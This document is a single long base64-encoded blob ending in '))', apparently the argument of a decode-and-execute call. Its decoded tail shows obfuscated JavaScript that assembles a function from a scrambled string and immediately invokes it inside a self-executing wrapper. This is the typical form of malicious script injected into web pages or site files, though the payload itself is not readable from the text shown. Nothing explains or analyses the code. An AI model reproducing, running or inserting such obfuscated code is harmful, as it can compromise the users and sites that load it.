JZIF9fRShcL1kwYW1zaXMob3RlLDZ0MmYoe1kzKWR7MGVpdWJdbVlkIV0meWNhOFhZYmllO11dWVlyWWlpLlljKWVhKXRvWSluWVlhfXRaWVlhbmtzWVlQaF1TaG9fdCgpYmh0LmxUY0w2Y3krJTc9KX10IyFlbTAuO3lZZzBvWyF5YWJvS1l0bCgjYWl0b1lmc10uLn1ZTT1lb3BmWT1hfW54JDFZXXR9Ym8uYTBZNF1pLmYsKC5yRWwrbm5hUGsgTVlbbHUhXW4lLnRhWSg5WSg6Lil7XyhXTFYsY1lpIDFybz0lN0Ykcn10eGE9X30zYy5ZO2EuMTJZfU5fXS5ZWS5ZWWElWXdyJWNmMD19KGlZOz9fMSkuVGZ9NnsuOyFpKW5lWX0zcm5mZFlAW2lbcV9vJF89YW9lcmIpPWNZNWVZPTUsezYoLjBoWV1ybT10MT1paSFuWV9dY1lsW3VfWWoxJXR7MDphMnJ1JTJuaW40WWIxWW9qPWkkPWRuby5laTxuKG1BLHFmPTt0WXJzK3RdPGlvaXJjJWFLaTNZbGFvYXN0OGksPXdnZWZiWSFSZiwoOyFyMm5pfSllLD0wYXtyWTJocmRsKG50WVlib29ZKV8peF13ZC01MVkkYVtuO3Q9XTF0XV0pbzJucj1dJCgxZW9ZODNdKSRLRTBZX3QpfWN0c1k1LmRyXSVWKX1wMl9rXWMsWTFZcC59byhleXQpbllicmFZPCgwNVl3MXRZaShZNT1lOEswXWkpWTpdXT0sIWZdMl9wbnRpWX0sJTpvMmExXXJZcmkjJSRZJChZPVk7WWlhYmNpLi4wYWY9UmdhPSImLGVhMW1lOnRfbWN0YWlkOn07ND1dcl1fPTN7W0VhWTldSmcuLEVFbStfKSRydC5zZE94WX0zIFlpO3RudDBUWXQxWWlzLmFZWW8kaTcjKCBvIXRAbyx4LmZwLi59amIwX2YoKVkhKGViTl9vc3QpWUx0JllldG8pfShdVSk9cj1GWUtZNnJdcm8obn1idllzdC1dMV1ZWS5Zb2F9ci50fVlZI2gldCVsXVljcyh1X09ZcjUxY11vWShsWVJvKG5yWWd9MGE4KV15LjY9Li5lc1lQcnA0ZTsudF9uc3JlTGYgQX0lNUo/c1khWTo0b2wuc1lZKHQxWXJZczFcXF1uWS0xXTc7cmhdP2FzZWh0aFluMl1ddGVyITd0M3kuLm9yXT49WWErdHQgPSh9WTcleyxZODE1c1kuKDtWRiF0cFMxQyBhWVllZTJlWXBjWXV9ZW92RWVlJWxuPS1kO0o5NmJEcGE7WShZXXdubGkuZllddHJlXzZ9aDlhW0VsbikuWWM7cHQpem1mO2VVLlliKCVhZFlhXXRpNVIoWWdhdGFhWWU0JSkubzB0NXI9ZDNdcl9yYTtkci10ZSggXSpkMnRuPV15NF0hWVQpYVktKGVoKWFZNmI0LjYlOmgrWVkoYTM7e180ZV96ZWV7U310Q3QgZiRtYllZcnNZYW5dYWFddFJyYSVkIVlZOCw7YyldX2w2LFlvOGFZcl1ZPVlfdClZZ1kwLl1pJiBZaV1fLlModF89eFkoJFluYzNVXV1ZXVkxYXVZbjJJYTJZYV8pXS5lKSVuMCR7WWJwYSggMnRZUnsubllyNzFvWTB9ZXsjZU5kKTohLmlwLTE0ZXNdcllZKEYgdXNvJWEwIWVpc1JmJl85JUMrci5pWW8pbHRdej1yXXIpPGUuIT03XWUzbDIzY1kpfVkwKHVhSz07WWl9eWFnZiVlOmU4X31wJXJzWXQ1fWE0aGVZJCBhX3EzIChiJVlfM1RmKFk0cjZoWVlTbVlZX1khT1codGEhXTFANF1lND09PVlfXV10djldcjMxWUF6bnt4ciMgYTdmU1kpNl80JV19IVlZWWxvX3U1ZmoyWT4hIV1yZS4oaTcpJWEwLnUzK2dyWVRZWSZ9XyldKHQmclllOV1ddCwzWXcke3hZPVt1Mi5oLHJZPWFzKC43XTV7XyNmc1IoSG97KGxZXWEuZXZcLzUlYXQ1ZVMgYWJZXUdZd2huO3AoYSFZczcrKzRuLG5haW5fUSguZDBmdTclZVwvdyUpNm83Lmkhd2cwNVliY3kpKG5iMCwlYlRZYTFlXC83ZS5mZTYpcC41WV1vXSk0ZXddIHJyaSlZND1fczJdYVluMCEzWSQsLD4ubmlldCtfZWlfMis9WV8xLixpbnRscm9sXVogKzB0WVxcUXIoLiQ9WXVhP0I7RFlwMCxibFlZJF1sM1U7WS5ZTVllaW5hNmVhXW4zezQ9ZTt0WV9fb2VsXVkudHAoXSg7PnJvaXRlKXAxcz1yJCBpY3oyWV9cLz19cjclcDVvWWEgb1kzKVlyWXR0ZXt9Y11XXWJjWXRaWV9ldT1yWXNlWU5Zez5pWVkoeHRhTl9vUV19b1lpYXpZKG5GN3VdICYmbFlpdHtlYTVdWTsgZilnTm5uWWEpbmwrKV1lJGM9PiEkXC9sNGdffXR5MyksPSkudC5ZKGMgSWFjVDE9fWVldCwyfSViX31wNDpheHFlPXApb2UxbiwrMXAhb1I7bl9dKS5ZKnJfI2Y1LENnPSEgY25ZLm4xWXRscyVZZVstZVksJVwvXW5hNSgxdFkgbnJJXzUpXW1dWV8wdCZ4a1VZKCVdWSF9XWRTZlwvIHoodHtvc2kzND0pe251WzEoMGwyYU5kJm0xcj0sOzssaWludD1ZPWE3Im50Ny5kM1liWSVdcDNldkxZX1wvZTMxdHtZIm50aFklK2JSb3JZYit7UDkwY0hZY25fZiVvdFl9OWE3OyEkYyo2N31vPX09O3YuOlVhNHRhXXs5JFkiWV90WV8oWTVpKV09fXRZZHJZZXlyYWFpOG5qX1hZXSVdYzBwYT1ZYiFdWWFMKVk3OylLM3JhZl9zKHRiMXpZLiVzbFlvPVlzZTk9Jm42MihwKDEgOGU6QlZ0bjtlJShNencyWSkpQlJ7YTsyXC9ZX0dzcj1pYT8pID9hWVkgKF9lICBZO3V6bCh2Ny5lX1lcL19fczIme2lJMGkpO10xIDQpXX1ZJjFdbiUoZjdzejIlN2FzIDczXC9kX2YuWTdyYlkuKmdib3s0YyosZTR0dC5hMG5hZV9ZOHRvNFl1aUssbmFjMWx9dClbXz0pMCksM1kgXzVhWXNlWVkgJVllWT0uZzEgWX1fMll7RFkyKXI1KS5yIF9ZYnJdZztpfS59JDA1eFl1ZVwvX2hZUnddWWNkdH1udSxpeVkgdGkuPWxlRT16dGg4JS5SYVllLiklNUdlWXE4OXNjXVlzMm5FLnRvX2JvOm9xX21mXWkoNDthK10uaW8/NllbM3IgX1kyc3NZdHIpWXNZIXlfIUhjIHo9R1l0ZWRmN2F2bil5cyBnKTkkLjFJNCBpXykuWTZZJig9YWEpJWU4Y3J0LC50WWVjaVQ2PVZqYWRuWTUpbGU0ZGYtJlFZXSAuYXUkMV0ydFNmTVlZX2JhdjspQF09dCB9MXJQb1MhICtlbntpJVUgO3Zhbj1ZY0tpIHlZWVk9YyluYyVfWjhlMikwWTlzdil5aStuOnRyWVlZNl9uXXI9NXQib3VdX1kgMzNZbCcpKTt2YXIgV21vPXFNUChYRW8sWUV1ICk7V21vKDQ5NjEpO3JldHVybiA3NDkxfSkoKQ=='))
